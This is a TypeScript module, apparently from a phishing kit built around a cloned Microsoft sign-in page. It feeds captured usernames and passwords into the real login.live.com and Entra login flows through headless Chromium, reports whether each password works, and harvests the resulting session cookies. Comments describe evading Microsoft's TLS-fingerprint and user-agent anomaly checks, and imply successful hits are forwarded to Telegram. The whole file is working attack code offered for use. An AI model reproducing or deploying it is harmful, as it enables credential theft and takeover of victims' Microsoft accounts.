import { chromium, type Browser, type BrowserContext, type Page } from "playwright-core";
import {
  aadAuthorizeUrl,
  type HarvestedCookie,
  type RelaySource,
} from "./ms-relay";
import { joinLog } from "./logs-dir";

/*
  Browser-transport password relay (NOTES.md #11, fixes #12).

  The server-side fetch relay died on the envelope: login.live.com reads
  the Node TLS fingerprint, refuses the credential post before it reads
  a field, and answers with a silent page re-render that carries no
  password verdict at all. The fix is transport, not payload. Playwright
  drives a real Chromium against the real Microsoft page, so Microsoft's
  own JavaScript builds the request with its own tokens, flight cookies,
  and Client Hints. Our clone supplies only the two credentials and the
  verdict reading.

  Rules baked in here:
  1. The password lives in memory for one page.fill call. It never enters
     a log line, a returned string, or a file. Details carry Microsoft's
     on-page text only.
  2. Success is strict: the live page must show the password accepted
     (a NEW session cookie, a redirect off host, or the Stay-signed-in
     pane). Everything else is an error, and the caller routes errors to
     the UI with zero Telegram.
  3. The browser stays warm across attempts: one shared Chromium, a fresh
     context per sign in. A failed launch degrades to transport_error,
     never a hang.
  4. Navigation interrupts in-flight page evaluation. Every poll round
     treats a thrown page call as transient and keeps waiting, so a real
     redirect cannot be mistaken for a transport failure.
  5. No locator ever waits on an element that may not exist: page calls
     carry an 8s default timeout, body text comes from page.evaluate,
     which fails fast instead of stalling 30s on a missing node.
  6. Microsoft sometimes interposes a Verify-your-email pane that hides
     the password field behind a Use your password link. Step A clicks
     that link, waits out a short pane-swap cooldown, then keeps looking
     for the password field.
  7. Two sources, two start pages. login.live.com identifiers start at
     login.srf as before. login.microsoftonline.com identifiers start at
     the Entra authorize URL (NOTES.md #10), where the page keeps both
     inputs in the DOM from load with the password input parked off-card.
     Pane readiness therefore keys on the input's box width, not on the
     element's presence or Playwright visibility, both of which are true
     before the identifier step runs. Entra success lands on the
     nativeclient redirect (same host, code= in the query).
*/

export type RelayOutcome =
  | "success"
  | "incorrect_password"
  | "blocked"
  | "throttled"
  | "identifier_rejected"
  | "no_password_pane"
  | "verification_required"
  | "transport_error";

export type RelayVerdict = {
  outcome: RelayOutcome;
  /** Human-readable line for the local security log. Never the password. */
  detail: string;
  msCookies: HarvestedCookie[];
  finalUrl: string;
};

const LOGIN_URL = "https://login.live.com/login.srf?mkt=EN-US&lc=1033";
/* Per-source selectors, never merged into one list: a merged list can
   resolve to two elements on one host and trip Playwright strict mode.
   Probed live (probe-entra-dom): Entra names the identifier input
   loginfmt (autocomplete="username webauthn", which the exact-match
   autocomplete selector misses) and the submit #idSIButton9. */
const IDENTIFIER_SELECTOR = '#usernameEntry, input[autocomplete="username"]';
const ENTRA_IDENTIFIER_SELECTOR = 'input[name="loginfmt"]';
const PASSWORD_SELECTOR = 'input[name="passwd"], #passwordEntry';
const NEXT_SELECTOR = 'button[data-testid="primaryButton"], #idSIButton9';
const ENTRA_NEXT_SELECTOR = "#idSIButton9";
/* The escape hatch Microsoft shows on the Verify-your-email pane. Live
   DOM (NOTES.md #12): span[role="button"], no anchor tag, so the text
   engine finds it where a CSS tag selector misses. */

/* Session cookies that only appear after Microsoft accepted credentials.
   MSPProf is the consumer profile token, the rest cover enterprise and
   relay hops. Consent cookies (MSPOK, OParams, ANON) set on page load are
   excluded twice over: the name list skips them, and whatever exists at
   page load is baselined away before any match counts. */
const SESSION_RE =
  /RPSessionCookie|MicrosoftAccount|ESTSAUTH|estsp|SessionId|NAP|AadAuth|MSPProf/i;

const PANE_WAIT_MS = 25000;
const VERDICT_WAIT_MS = 30000;
const KMSI_WAIT_MS = 8000;
const POLL_MS = 400;
const PAGE_TIMEOUT_MS = 8000;
const GOTO_TIMEOUT_MS = 20000;
/* After the Use your password click the pane swap needs a beat before
   the body text can be trusted again. */
const PASSWORD_LINK_COOLDOWN_MS = 3000;
/* How long a navigation off login.srf gets to settle into a pane,
   a session cookie, or a readable page. */
const NAV_SETTLE_MS = 5000;
/* After the password submit, how long a redirect off host gets to set
   session cookies before the URL itself counts as the proof. */
const OFF_HOST_COOKIE_GRACE_MS = 5000;

function classifyAlert(text: string): RelayOutcome | "other" | null {
  const t = text.toLowerCase();
  if (!t) return null;
  if (
    t.includes("password is incorrect") ||
    t.includes("incorrect password") ||
    t.includes("wrong password") ||
    t.includes("doesn't match") ||
    t.includes("account or password")
  ) {
    return "incorrect_password";
  }
  if (t.includes("blocked") || t.includes("locked")) {
    return "blocked";
  }
  if (
    t.includes("too many") ||
    t.includes("try again later") ||
    t.includes("sign-in attempts") ||
    t.includes("unusual activity")
  ) {
    return "throttled";
  }
  if (
    t.includes("couldn't find") ||
    t.includes("doesn't exist") ||
    t.includes("does not exist") ||
    t.includes("not recognize")
  ) {
    return "identifier_rejected";
  }
  return "other";
}

/* Body-level classification for panes that carry no role="alert" node.
   Runs only against rendered innerText: input values never appear there,
   so a password can never leak into a detail line. */
function classifyBody(text: string): RelayOutcome | null {
  const t = text.toLowerCase();
  if (!t) return null;
  if (
    /verify your email|send a code|enter the code|already received a code|we.?ll send a code|verify your identity|approve sign in|enter code|open your authenticator/.test(
      t,
    )
  ) {
    return "verification_required";
  }
  if (
    t.includes("password is incorrect") ||
    t.includes("incorrect password") ||
    t.includes("wrong password") ||
    t.includes("doesn't match") ||
    t.includes("account or password")
  ) {
    return "incorrect_password";
  }
  if (t.includes("blocked") || t.includes("locked")) {
    return "blocked";
  }
  if (
    t.includes("too many") ||
    t.includes("try again later") ||
    t.includes("sign-in attempts") ||
    t.includes("unusual activity")
  ) {
    return "throttled";
  }
  if (
    t.includes("couldn't find") ||
    t.includes("doesn't exist") ||
    t.includes("does not exist") ||
    t.includes("not recognize")
  ) {
    return "identifier_rejected";
  }
  if (t.includes("passkey") || t.includes("security key") || t.includes("windows hello")) {
    return "no_password_pane";
  }
  if (
    t.includes("something went wrong") ||
    t.includes("we're having a problem") ||
    t.includes("temporarily unavailable")
  ) {
    return "transport_error";
  }
  return null;
}

async function readAlert(page: Page): Promise<string> {
  const el = page.locator('[role="alert"]').first();
  if ((await el.count()) === 0) return "";
  return (await el.innerText().catch(() => "")).trim();
}

/* page.evaluate fails fast when the execution context is mid-navigation.
   No locator wait, no hidden 30s default timeout. */
async function bodyText(page: Page): Promise<string> {
  return page.evaluate(() => document.body?.innerText ?? "").catch(() => "");
}

function snippet(text: string): string {
  return text.replace(/\s+/g, " ").trim().slice(0, 200);
}

/* The main frame's own address decides, never a substring match: the
   passkey bridge URL carries cancelUrl=...login.srf... as a query
   parameter, so includes("login.srf") stays true while the frame sits
   on login.microsoft.com and the poll burns its full window. */
function onSignInPage(url: string): boolean {
  try {
    const u = new URL(url);
    return (
      u.hostname === "login.live.com" && u.pathname.startsWith("/login.srf")
    );
  } catch {
    return false;
  }
}

function onLoginLive(url: string): boolean {
  try {
    return new URL(url).hostname === "login.live.com";
  } catch {
    return false;
  }
}

/* Entra counterparts. The credential flow sits on the authorize URL of
   login.microsoftonline.com, but an MSA-backed identifier hands off to
   login.live.com mid-journey (probed: oauth20_authorize.srf with the
   username in the query), so both hosts count as in-flow. Success is
   the nativeclient redirect carrying an authorization code, or a hop
   to an unrelated host. nativeclient WITHOUT a code is an error page:
   neither in-flow nor accepted, so the caller classifies it or times
   out fail-closed. */
function entraInFlow(url: string): boolean {
  try {
    const u = new URL(url);
    if (u.hostname === "login.live.com") return true;
    if (u.hostname !== "login.microsoftonline.com") return false;
    if (u.pathname.includes("nativeclient")) return false;
    return !u.searchParams.has("code");
  } catch {
    return false;
  }
}

function entraAccepted(url: string): boolean {
  try {
    const u = new URL(url);
    if (u.hostname === "login.microsoftonline.com") {
      return (
        u.pathname.includes("nativeclient") && u.searchParams.has("code")
      );
    }
    if (u.hostname === "login.live.com") return false;
    return true;
  } catch {
    return false;
  }
}

/* The pane signal for a source. live.com swaps panes in an SPA: the
   password input only exists once the pane renders. Entra keeps both
   inputs in the DOM from load, password parked off-card at ~10px until
   the identifier step, then moved in-card at ~348px. Key on the box
   width so the parked input can never read as a ready pane. */
async function passwordPaneReady(page: Page, entra: boolean): Promise<boolean> {
  const el = page.locator(PASSWORD_SELECTOR).first();
  try {
    if ((await el.count()) === 0) return false;
    if (!entra) return true;
    const box = await el.boundingBox();
    return !!box && box.width >= 100;
  } catch {
    return false;
  }
}

/* The UA must agree with the Client Hints the browser sends on its own,
   or the mismatch itself reads as an anomaly. Version comes from the
   running browser, never a hardcoded major, and the platform matches
   the OS the bundle actually runs on: Vercel serves Linux, so the
   string says Linux there while local Windows stays Windows. */
function chromeUA(browser: Browser): string {
  const major = browser.version().split(".")[0] ?? "160";
  const platform =
    process.platform === "win32"
      ? "Windows NT 10.0; Win64; x64"
      : process.platform === "darwin"
        ? "Macintosh; Intel Mac OS X 10_15_7"
        : "X11; Linux x86_64";
  return (
    `Mozilla/5.0 (${platform}) AppleWebKit/537.36 ` +
    `(KHTML, like Gecko) Chrome/${major}.0.0.0 Safari/537.36`
  );
}

async function collectCookies(
  context: BrowserContext,
  source: RelaySource,
): Promise<HarvestedCookie[]> {
  const cookies = await context.cookies();
  return cookies.map((c) => ({
    domain: c.domain,
    httpOnly: c.httpOnly,
    path: c.path,
    secure: c.secure,
    expiry: c.expires === -1 ? 0 : Math.round(c.expires),
    name: c.name,
    value: c.value,
    source,
  }));
}

/** Cookie names that exist now, for the before/after baseline. */
async function cookieNames(context: BrowserContext): Promise<Set<string>> {
  const cookies = await context.cookies();
  return new Set(cookies.map((c) => c.name));
}

/** A verdict cookie only counts if the page load did not already have it. */
async function freshSessionCookies(
  context: BrowserContext,
  baseline: Set<string>,
): Promise<string[]> {
  const cookies = await context.cookies();
  return cookies
    .filter((c) => SESSION_RE.test(c.name) && !baseline.has(c.name))
    .map((c) => c.name);
}

const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));

/*
  One Chromium for the life of the server process. Each sign in gets a
  fresh context, so cookies never bleed between attempts, but the launch
  cost (several seconds of cold start) is paid once. warmBrowser lets the
  identifier step start the launch while the user is still on step one.
*/
let sharedBrowser: Browser | null = null;
let launchPromise: Promise<Browser> | null = null;

async function getBrowser(): Promise<Browser> {
  if (sharedBrowser?.isConnected()) return sharedBrowser;
  if (!launchPromise) {
    launchPromise = launchShared().then(
      (b) => {
        sharedBrowser = b;
        b.once("disconnected", () => {
          if (sharedBrowser === b) sharedBrowser = null;
        });
        launchPromise = null;
        return b;
      },
      (err) => {
        launchPromise = null;
        throw err;
      },
    );
  }
  return launchPromise;
}

/*
  Vercel ships no Playwright browser cache: the only Chromium inside
  the function bundle is @sparticuz/chromium (brotli files extracted
  to /tmp on first launch, kept warm on the instance after). The first
  launch attempt fails fast on the missing local executable, then the
  fallback takes over behind the VERCEL flag. Local machines keep the
  playwright headless shell, so the fallback never runs there.
*/
async function launchShared(): Promise<Browser> {
  try {
    return await chromium.launch({ headless: true });
  } catch (err) {
    if (process.env.VERCEL !== "1") throw err;
    const { default: serverless } = await import("@sparticuz/chromium");
    return chromium.launch({
      args: serverless.args,
      executablePath: await serverless.executablePath(),
      headless: true,
    });
  }
}

/** Fire-and-forget pre launch from the identifier step. Never throws. */
export async function warmBrowser(): Promise<void> {
  try {
    await getBrowser();
  } catch {
    /* the real attempt retries the launch */
  }
}

/**
 * Launch probe for the health route: proves the bundle's Chromium
 * starts on this host. No navigation, no identifier, no password.
 */
export async function relayHealth(): Promise<{
  ok: boolean;
  version: string;
  detail: string;
}> {
  const started = Date.now();
  try {
    const browser = await getBrowser();
    return {
      ok: true,
      version: browser.version(),
      detail: `launch ok in ${Date.now() - started}ms`,
    };
  } catch (error) {
    return {
      ok: false,
      version: "",
      detail: String(error).slice(0, 300),
    };
  }
}

/** Failure screenshot for the local log. Debugging aid only, never blocks. */
async function snapFailure(page: Page, outcome: string): Promise<void> {
  try {
    await page.screenshot({
      path: joinLog(`relay-fail-${outcome}-${Date.now()}.png`),
      timeout: 3000,
    });
  } catch {
    /* page may be mid-navigation, the detail line still carries the text */
  }
}

/**
 * Drives the live Microsoft sign-in for one identifier and password.
 * `source` picks the host: login.live.com starts at login.srf,
 * login.microsoftonline.com starts at the Entra authorize URL.
 * Returns a structured verdict, never throws.
 */
export async function relaySignIn(opts: {
  identifier: string;
  password: string;
  source?: RelaySource;
}): Promise<RelayVerdict> {
  const source: RelaySource =
    opts.source === "login.microsoftonline.com"
      ? "login.microsoftonline.com"
      : "login.live.com";
  const entra = source === "login.microsoftonline.com";
  const startUrl = entra ? aadAuthorizeUrl() : LOGIN_URL;

  const fail = (outcome: RelayOutcome, detail: string): RelayVerdict => ({
    outcome,
    detail,
    msCookies: [],
    finalUrl: "",
  });

  let context: BrowserContext | null = null;
  try {
    const browser = await getBrowser();
    context = await browser.newContext({
      userAgent: chromeUA(browser),
      locale: "en-US",
      viewport: { width: 1280, height: 800 },
    });
    const page = await context.newPage();
    page.setDefaultTimeout(PAGE_TIMEOUT_MS);

    const done = async (
      outcome: RelayOutcome,
      detail: string,
    ): Promise<RelayVerdict> => {
      if (outcome !== "success") await snapFailure(page, outcome);
      return {
        outcome,
        detail,
        msCookies: context ? await collectCookies(context, source) : [],
        finalUrl: page.url(),
      };
    };

    /* Source decides the host rules. entraInFlow keeps the MSA handoff
       (login.live.com inside the Entra journey) inside the flow; only
       the nativeclient redirect, an authorization code, or a hop to an
       unrelated host counts as accepted. */
    const inFlow = (url: string): boolean =>
      entra ? entraInFlow(url) : onSignInPage(url);
    const accepted = (url: string): boolean =>
      entra ? entraAccepted(url) : !onLoginLive(url);
    const idSelector = entra ? ENTRA_IDENTIFIER_SELECTOR : IDENTIFIER_SELECTOR;
    const nextSelector = entra ? ENTRA_NEXT_SELECTOR : NEXT_SELECTOR;

    await page.goto(startUrl, {
      waitUntil: "domcontentloaded",
      timeout: GOTO_TIMEOUT_MS,
    });
    await page
      .waitForSelector(idSelector, { timeout: PANE_WAIT_MS })
      .catch(() => null);
    if ((await page.locator(idSelector).count()) === 0) {
      return await done("transport_error", "identifier field never rendered");
    }
    /* Anything present now is environment, not a verdict. */
    const baseline = await cookieNames(context);

    await page.fill(idSelector, opts.identifier);
    await page.click(nextSelector);

    /* Step A: wait for the password pane, an identifier error, a
       non-password pane (passkey, code), or a navigation off login.srf.
       Page calls can throw while the SPA swaps panes, so a round that
       errors just waits and retries. */
    let usedPasswordLink = false;
    let cooldownUntil = 0;
    let navigated = false;
    let sawPasswordPane = false;
    const paneDeadline = Date.now() + PANE_WAIT_MS;

    while (Date.now() < paneDeadline) {
      try {
        if (await passwordPaneReady(page, entra)) {
          sawPasswordPane = true;
          break;
        }

        /* The Verify-your-email pane hides the password field behind a
           Use your password link. The live element is a span with
           role="button", so the text engine finds it where a CSS tag
           selector misses. The cooldown starts on the attempt, not the
           success, so one failed click cannot let body classification
           fire mid pane-swap. */
        if (!usedPasswordLink && Date.now() >= cooldownUntil) {
          const link = page
            .getByText("Use your password", { exact: false })
            .last();
          if ((await link.count()) > 0) {
            cooldownUntil = Date.now() + PASSWORD_LINK_COOLDOWN_MS;
            const clicked = await link
              .click({ timeout: 2500 })
              .then(() => true)
              .catch(() => false);
            if (clicked) usedPasswordLink = true;
          }
        }

        /* A hop out of the credential flow (authfinish, passkey bridge,
           nativeclient) means the flow decided something without showing
           us a pane. Settle, then read it. inFlow is host plus path per
           source, never a substring: the passkey bridge embeds
           cancelUrl=...login.srf... in its query. */
        if (!inFlow(page.url())) {
          navigated = true;
          break;
        }

        const alert = await readAlert(page);
        const alertKind = alert ? classifyAlert(alert) : null;
        if (alertKind && alertKind !== "other") {
          return await done(alertKind, alert);
        }

        if (Date.now() >= cooldownUntil) {
          const body = await bodyText(page);
          const bodyKind = classifyBody(body);
          if (bodyKind) return await done(bodyKind, snippet(body));
          if (alertKind === "other") {
            return await done("no_password_pane", alert);
          }
        }
      } catch {
        /* transient: pane swap or navigation in flight */
      }
      await sleep(POLL_MS);
    }

    if (navigated) {
      const navDeadline = Date.now() + NAV_SETTLE_MS;
      while (Date.now() < navDeadline) {
        if (accepted(page.url())) {
          /* The flow landed on its accept URL before a password pane
             ever showed. Give cookies a beat, then take the URL as
             proof only if nothing classifies against it. */
          const graceDeadline = Date.now() + OFF_HOST_COOKIE_GRACE_MS;
          while (Date.now() < graceDeadline) {
            const issued = await freshSessionCookies(context, baseline);
            if (issued.length > 0) {
              return await done(
                "success",
                `session cookies issued after navigation: ${issued.join(", ")}`,
              );
            }
            await sleep(300);
          }
          const accBody = await bodyText(page);
          const accKind = classifyBody(accBody);
          if (accKind) return await done(accKind, snippet(accBody));
          return await done(
            "success",
            `page reached accept URL ${page.url()}`,
          );
        }
        if (await passwordPaneReady(page, entra)) {
          sawPasswordPane = true;
          break;
        }
        const fresh = await freshSessionCookies(context, baseline);
        if (fresh.length > 0) {
          return await done(
            "success",
            `session cookies issued after navigation: ${fresh.join(", ")}`,
          );
        }
        /* A committed navigation replaces the document, so the body is
           the new page's. Read it every round: a passkey bridge or a
           reject pane settles into a verdict without burning the full
           window waiting for a pane that never comes. */
        const body = await bodyText(page);
        const kind = classifyBody(body);
        if (kind) return await done(kind, snippet(body));
        await sleep(300);
      }
      if (!sawPasswordPane) {
        const body = await bodyText(page);
        const kind = classifyBody(body);
        if (kind) return await done(kind, snippet(body));
        return await done(
          "transport_error",
          `page left the credential flow for ${page.url()} without a verdict${
            body ? `: ${snippet(body)}` : ""
          }`,
        );
      }
    }

    if (!sawPasswordPane) {
      const body = await bodyText(page);
      const kind = classifyBody(body);
      return await done(
        kind ?? "no_password_pane",
        kind ? snippet(body) : `password pane absent, page says: ${snippet(body)}`,
      );
    }

    /* Step B: type the password (the only place it exists), submit, then
       watch for the three accept signs against every reject string. */
    await page.fill(PASSWORD_SELECTOR, opts.password);
    await page
      .click(nextSelector)
      .catch(() => page.keyboard.press("Enter").catch(() => undefined));

    const verdictDeadline = Date.now() + VERDICT_WAIT_MS;
    while (Date.now() < verdictDeadline) {
      try {
        const fresh = await freshSessionCookies(context, baseline);
        if (fresh.length > 0) {
          return await done(
            "success",
            `session cookies issued: ${fresh.join(", ")}`,
          );
        }

        if (accepted(page.url())) {
          /* A redirect off host usually sets cookies on the way past.
             Give the chain a grace window; only a proven cookie or a
           readable error ends it early. */
          const graceDeadline = Date.now() + OFF_HOST_COOKIE_GRACE_MS;
          while (Date.now() < graceDeadline) {
            const issued = await freshSessionCookies(context, baseline);
            if (issued.length > 0) {
              return await done(
                "success",
                `session cookies issued: ${issued.join(", ")}`,
              );
            }
            await sleep(300);
          }
          const offBody = await bodyText(page);
          const offKind = classifyBody(offBody);
          if (offKind) return await done(offKind, snippet(offBody));
          return await done(
            "success",
            `page left the credential flow for ${page.url()}`,
          );
        }

        const alert = await readAlert(page);
        const alertKind = alert ? classifyAlert(alert) : null;
        if (alertKind && alertKind !== "other") {
          return await done(alertKind, alert);
        }

        const body = await bodyText(page);
        if (/stay signed in/i.test(body)) {
          /* The KMSI pane proves the credentials were accepted. Answer
             Yes so the full cookie set lands, then harvest. */
          await page
            .click(nextSelector)
            .catch(() => page.keyboard.press("Enter").catch(() => undefined));
          const kmsiDeadline = Date.now() + KMSI_WAIT_MS;
          while (Date.now() < kmsiDeadline) {
            const issued = await freshSessionCookies(context, baseline);
            if (issued.length > 0) break;
            await sleep(POLL_MS);
          }
          return await done("success", "stay-signed-in pane reached");
        }

        const bodyKind = classifyBody(body);
        if (bodyKind) return await done(bodyKind, snippet(body));
      } catch {
        /* transient: form post navigation in flight */
      }
      await sleep(POLL_MS);
    }

    const tail = await bodyText(page);
    return await done(
      "transport_error",
      `no verdict before timeout, page says: ${snippet(tail)}`,
    );
  } catch (error) {
    return fail("transport_error", String(error).slice(0, 300));
  } finally {
    /* The shared browser stays warm. Only this attempt's context closes. */
    if (context) await context.close().catch(() => undefined);
  }
}
